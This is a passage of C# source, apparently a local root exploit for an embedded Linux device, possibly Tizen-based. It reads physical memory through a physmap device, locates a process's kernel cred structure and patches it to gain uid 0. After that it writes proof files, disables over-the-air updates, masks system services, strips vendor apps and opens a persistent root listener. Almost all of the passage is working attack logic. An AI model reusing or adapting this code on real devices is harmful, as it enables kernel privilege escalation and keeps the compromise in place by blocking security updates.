                    {
                        byte[] st = ReadPhys(V2P(child), 0x800);
                        for (int o = 0; o + 4 <= st.Length; o += 4)
                        {
                            uint v = U32(st, o);
                            if (!Kptr(v)) continue;
                            if (CommAt(v, selfTag)) { parent = v; break; }
                        }
                    }
                    catch { }
                    if (parent != 0)
                    {
                        uint cred = 0, real = 0;
                        try { cred = U32(ReadPhys(V2P(parent) + O_CRED, 4), 0); } catch { }
                        try { real = U32(ReadPhys(V2P(parent) + O_REAL, 4), 0); } catch { }
                        Beacon("parent=" + parent.ToString("x8") + " cred=" + cred.ToString("x8"));
                        // v43: same consistent-pair rule as the direct-parent path.
                        if (SameCredPair(cred, real) && CredUid(cred) == 5001) PatchCred(cred);
                        else if (CredUid(cred) == 5001 || CredUid(real) == 5001)
                            Beacon("skip cred!=real parent c=" + cred.ToString("x8") +
                                   " r=" + real.ToString("x8"));
                        Beacon("parent-patch uid=" + getuid());
                        if (getuid() == 0) break;
                    }
                    Thread.Sleep(700);
                }
                if (getuid() != 0)
                {
                    Beacon("fail round " + round);
                    KillChildren();
                }
            }   // end rounds

            ReapChildren();
            uint uid = getuid();

            if (uid == 0)
            {
                try { File.Delete(TryFile); } catch { }   // reset the counter for the next boot
                string proof = "DSHROOT uid=" + uid + " pid=" + Environment.ProcessId +
                               " self=" + self.ToString("x8") + " kernel=" + baseAddr.ToString("x8") +
                               " init_task=" + initVirt.ToString("x8") + "\n";
                try { Directory.CreateDirectory("/opt/usr/system"); File.WriteAllText(SysProof, proof); } catch { }
                try { File.WriteAllText(Share + "/root_proof.txt", proof); } catch { }
                Beacon("SUCCESS-R00T " + proof.Replace("\n", " "));
                // Pin OTA off in the background: three buxton2ctl spawns used to
                // sit between the root and the listener, delaying the only thing
                // that makes the set usable.  Run() is per-call safe now
                // (unique temp files), so this cannot collide with a command.
                new Thread(() => { try { AutoUpdateOff(); } catch { } }).Start();

                // free the physmap node so the browser path works again
                CloseDevice();

                // v42: re-assert the service masks (own thread, after
                // CloseDevice, never in front of the listener; a slow systemctl
                // or a hung dbus call must not delay the channel).
                new Thread(() =>
                {
                    try { MaskServices(); }
                    catch (Exception e) { Beacon("masks exception " + e.GetType().Name); }
                }).Start();

                // v49: repair the app half (package rows + vendor sentinels) on
                // its own thread, gated by the armed marker; never in front of
                // the listener, and an exception cannot take the channel down.
                new Thread(() =>
                {
                    try { ReassertDebloatApps(); }
                    catch (Exception e) { Beacon("apps exception " + e.GetType().Name); }
                }).Start();

                // Landmark children sleep 120 s; a later kill -9 reparents them
                // to init and the next AUL launch wastes fast attempts on them.
                KillChildren();

                RootChannel();   // never returns
            }
            if (fastMode)
            {
                // Exit so AUL relaunches us (~1 s).  A fresh process re-mmaps the
                // device and reads coherent memory - measurably faster than the
                // in-process retry loop, which kept re-reading the same bad state.
                // Release the device first: AUL's relaunch must not race our own
                // dying process for the same node.
                CloseDevice();
                KillChildren();
                Beacon("fast-exit attempt=" + attempt);
                Thread.Sleep(2000);
                Environment.Exit(0);
            }
            // v45: a LONG-mode pass that did not root exits for a fresh process,
            // bounded per boot.  The 2026-11-01 deploy restart spent five minutes
            // re-reading one stale mapping (the child WAS latched - evidence
            // existed - but self was unreadable, the direct parent read high and
            // the process-wide cred-scan budget was gone).  Only a fresh process
            // re-rolls the mmap; an in-process idle just repeats the same reads.
            // After LongExitMax exits, fall back to the old idle so a
            // pathological boot cannot become a relaunch storm.
            int longExits = 0;
            try
            {
                if (File.Exists(LongFile))
                    int.TryParse(File.ReadAllText(LongFile).Trim(), out longExits);
            }
            catch { }
            if (longExits < LongExitMax)
            {
                // v48: exit only when the incremented count persisted.  A failed
                // write would let the relaunch re-read the same count and make
                // the cap uncountable, so stay in-process instead (the old idle).
                if (WriteCounter(LongFile, longExits + 1))
                {
                    CloseDevice();
                    KillChildren();
                    Beacon("long-exit attempt=" + attempt + " count=" + (longExits + 1));
                    Thread.Sleep(2000);
                    Environment.Exit(0);
                }
                Beacon("long-exit suppressed (counter write failed)");
            }
            // Long mode exhausted its rounds, or the exit counter could not be
            // persisted: release the node and the landmark children before
            // idling, so the browser lane is not blocked for the whole sleep
            // (v39: it used to keep the opener until exit).
            CloseDevice();
            KillChildren();
            Thread.Sleep(120000);
        }
        catch (Exception e)
        {
            // Release the node and the landmark children before idling: this path
            // used to sleep 20 s holding the opener, blocking the browser lane.
            Beacon("exception " + e.GetType().Name + ": " + e.Message);
            CloseDevice();
            KillChildren();
            Thread.Sleep(20000);
        }
    }
}
